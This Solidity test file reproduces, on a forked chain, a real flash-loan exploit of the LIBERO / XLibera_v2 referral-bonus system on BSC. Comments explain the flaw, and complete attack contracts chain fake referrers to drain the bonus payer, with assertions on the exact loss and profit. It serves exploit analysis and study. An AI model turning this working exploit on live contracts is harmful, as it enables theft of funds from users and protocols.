// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 73,531,384 LIBERO left the referral-bonus payer in this tx (2,637,046,619 -> 2,563,515,235); the attacker made 1.2987 BNB
// Attacker : https://bscscan.com/address/0x2d93ae53899797b4f87995a1bf0325405b5dd398
// Attack Contract : https://bscscan.com/address/0x9bddfa59a3610357d29bfbd5001f31cdae880d43
// Vulnerable Contract : https://bscscan.com/address/0xc6631cf07dcea65c51e54bb7bcdacfeea0e10174 (XLibera_v2 Bank, claimReferralBonus)
// Attack Tx : https://bscscan.com/tx/0xce5e88907a257ae333860d6b83f81a49deca7525b5b0a0c1b238a6ebd439b9ce

// @Info
// Vulnerable Contract Code : not verified (implementations: bank 0x0c79..., lock 0x146d..., dividend tracker 0x5e8b..., payer 0x87e4...)
// Victim : https://bscscan.com/address/0x87e4e0bb89a7ed3398690d939512e2f87148c783 (holds the LIBERO that referral bonuses are paid from)
// Flash loan : PancakeSwap V3 USDT/WBNB pool, 373.72 WBNB

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136153808321536208
//
// The implementations are not verified, so this is the behaviour seen in the trace. Locking Cake-LP in the lock
// contract (createLock(amount, days, referrer)) mints XLibera_v2 power and records the referrer. Anyone can add
// LIBERO to the LIBERO dividend tracker (0x1c85...) by transferring it there; the bank's claim (0x60c43e2f) then
// pays each holder its share by power. When a holder claims, the bank credits the five accounts above it in the
// referral chain with 5%, 2.5%, 1%, 1% and 0.5% of the claimed amount, and claimReferralBonus() pays that from the
// payer 0x87e4...'s own balance. The bonus is 10% of whatever was claimed, with no check that the claimed dividend
// came from the protocol and no lock-up between deposit, claim and bonus.
//
// The attacker flash-borrows 373.72 WBNB from a PancakeSwap V3 pool, turns 0.33 WBNB into KOL/SOL Cake-LP, locks
// 14 wei of it from each of five contracts chained as each other's referrers and the rest from a sixth contract
// at the bottom of the chain (it then holds almost all of the power), buys LIBERO with 371.39 WBNB straight into
// the dividend tracker, claims it back (735,313,842.92 of 735,313,842.92 LIBERO), and has the five referrers claim
// 73,531,384 LIBERO of bonus. LIBERO only moves to or from fee-exempt addresses (initialDistributionFinished is
// false; fees 15% / 30%), so everything is sold through 0x1f61..., an existing fee-exempt contract whose function
// 0x3841ee79(token, amount, to) sells its balance on PancakeSwap for the caller. The sale returns 373.04 WBNB.
//
// The amounts (loan, 0.33 WBNB for the LP, 14 wei, 2 WBNB + 1 wei left unspent) are the attack's own. The PoC runs
// the same sequence from freshly deployed contracts; the WBNB left after repaying equals the BNB the attack contract
// sent out, to the wei (1.298651937590782138).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256, uint256);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface ILiberoLock {
    function createLock(uint256 amount, uint256 lockDays, address referrer) external;
}

interface ILiberoBank {
    function claimReferralBonus() external;
}

IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant SOL = IERC20(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF);
IERC20 constant KOL = IERC20(0x5569eDD2e1535Be2003470b2663F2Ff77e83d27e);
IERC20 constant LIBERO = IERC20(0x0DFCb45EAE071B3b846E220560Bbcdd958414d78);
IERC20 constant KOL_SOL_LP = IERC20(0x0717BeA0F5F52912a78dC114e5EE89B32170670c);
ILiberoLock constant LOCK = ILiberoLock(0x2a873F66084FbE4f284771F199FCA94fbea0054e);
ILiberoBank constant BANK = ILiberoBank(0xC6631cf07DCEA65C51E54bb7bcdacFeea0E10174); // XLibera_v2 Bank
address constant SELLER = 0x1F614De067F553C87A459567B3a9B54679Fa0024; // fee-exempt in LIBERO

contract LIBERO_exp is BaseTestWithBalanceLog {
    address constant PAYER = 0x87e4e0Bb89a7Ed3398690D939512E2F87148c783;

    LIBEROAttacker attackContract;

    function setUp() public {
        // The block before the attack; the attack tx is the second tx of block 140655443.
        vm.createSelectFork("bsc", 140_655_443 - 1);
        attackContract = new LIBEROAttacker();
        attacker = address(attackContract);
        fundingToken = address(WBNB);
        vm.label(PAYER, "ReferralBonusPayer");
        vm.label(address(BANK), "XLiberaBank");
        vm.label(address(LOCK), "XLiberaLock");
        vm.label(address(LIBERO), "LIBERO");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(KOL_SOL_LP), "KOL/SOL Cake-LP");
        vm.label(SELLER, "fee-exempt seller");
        vm.label(0x1C859524c5Fea8c19739780dDEc2E507F8985f08, "LIBERO dividend tracker");
        vm.label(0x172fcD41E0913e95784454622d1c3724f546f849, "PancakeSwap V3 USDT/WBNB pool");
    }

    function testExploit() public balanceLog {
        uint256 payerBefore = LIBERO.balanceOf(PAYER);

        attackContract.attack();

        uint256 payerAfter = LIBERO.balanceOf(PAYER);
        uint256 profit = WBNB.balanceOf(address(attackContract));
        emit log_named_decimal_uint("payer LIBERO before", payerBefore, 18);
        emit log_named_decimal_uint("payer LIBERO after", payerAfter, 18);
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        // Transfer logs of the attack tx: LIBERO from the payer to the five referrers.
        assertEq(payerBefore - payerAfter, 73_531_384_292_141_924_604_353_675);
        // Withdrawal log of the attack tx: the WBNB the attack contract unwrapped and sent out as BNB.
        assertEq(profit, 1_298_651_937_590_782_138);
    }
}

// One locker. The attack uses six: five referrers and the account that holds the power.
contract LIBEROLocker {
    address immutable owner = msg.sender;

    function lock(uint256 amount, address referrer) external {
        require(msg.sender == owner, "owner");
        KOL_SOL_LP.approve(address(LOCK), amount);
        LOCK.createLock(amount, 1460, referrer);
    }

    // Claims this account's dividends from every tracker of the bank (unverified, selector 0x60c43e2f).
    function claimDividends() external {
        require(msg.sender == owner, "owner");
        (bool ok,) = address(BANK).call(abi.encodeWithSelector(0x60c43e2f));
        require(ok, "claim failed");
        LIBERO.transfer(SELLER, LIBERO.balanceOf(address(this)));
    }

    function claimBonus() external {
        require(msg.sender == owner, "owner");
        BANK.claimReferralBonus();
        LIBERO.transfer(SELLER, LIBERO.balanceOf(address(this)));
    }
}

contract LIBEROAttacker {
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // token1 = WBNB
    IRouter constant PANCAKE = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IRouter constant BABY = IRouter(0x325E343f1dE602396E256B67eFd1F61C3A6B38Bd);
    address constant DIVIDEND_TRACKER = 0x1C859524c5Fea8c19739780dDEc2E507F8985f08; // LIBERO dividends of the bank

    uint256 constant LOAN = 373_722_905_229_642_969_590;
    uint256 constant LP_SEED = 0.33 ether;
    uint256 constant UNSPENT = 2 ether + 1;
    uint256 constant REFERRER_LOCK = 14;

    function attack() external {
        FLASH_POOL.flash(address(this), 0, LOAN, "");
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL), "not the pool");
        WBNB.approve(address(PANCAKE), type(uint256).max);
        WBNB.approve(address(BABY), type(uint256).max);
        SOL.approve(address(PANCAKE), type(uint256).max);
        SOL.approve(address(BABY), type(uint256).max);
        KOL.approve(address(PANCAKE), type(uint256).max);

        // 1. 0.33 WBNB -> SOL, half of the SOL -> KOL, both into the KOL/SOL pair.
        swap(BABY, WBNB, SOL, LP_SEED, address(this));
        swap(PANCAKE, SOL, KOL, SOL.balanceOf(address(this)) / 2, address(this));
        PANCAKE.addLiquidity(
            address(KOL),
            address(SOL),
            KOL.balanceOf(address(this)),
            SOL.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );

        // 2. Five referrers, each the referrer of the one before it; the staker sits below the first.
        LIBEROLocker[5] memory referrers;
        for (uint256 i = 0; i < 5; i++) {
            referrers[i] = new LIBEROLocker();
        }
        for (uint256 i = 0; i < 5; i++) {
            KOL_SOL_LP.transfer(address(referrers[i]), REFERRER_LOCK);
            referrers[i].lock(REFERRER_LOCK, i < 4 ? address(referrers[i + 1]) : address(0));
        }
        LIBEROLocker staker = new LIBEROLocker();
        uint256 lp = KOL_SOL_LP.balanceOf(address(this));
        KOL_SOL_LP.transfer(address(staker), lp);
        staker.lock(lp, address(referrers[0]));

        // 3. Buy LIBERO straight into the dividend tracker and claim it back; the referrers claim their bonus.
        swap(PANCAKE, WBNB, LIBERO, WBNB.balanceOf(address(this)) - UNSPENT, DIVIDEND_TRACKER);
        staker.claimDividends();
        for (uint256 i = 0; i < 5; i++) {
            referrers[i].claimBonus();
        }

        // 4. The fee-exempt seller turns the LIBERO it now holds into WBNB for this contract.
        (bool ok,) =
            SELLER.call(abi.encodeWithSelector(0x3841ee79, address(LIBERO), LIBERO.balanceOf(SELLER), address(this)));
        require(ok, "sale failed");
        swap(BABY, SOL, WBNB, SOL.balanceOf(address(this)), address(this));

        require(WBNB.balanceOf(address(this)) >= LOAN + fee1, "cannot repay");
        WBNB.transfer(address(FLASH_POOL), LOAN + fee1);
    }

    function swap(IRouter router, IERC20 from, IERC20 to, uint256 amount, address recipient) internal {
        address[] memory path = new address[](2);
        path[0] = address(from);
        path[1] = address(to);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, recipient, block.timestamp);
    }
}
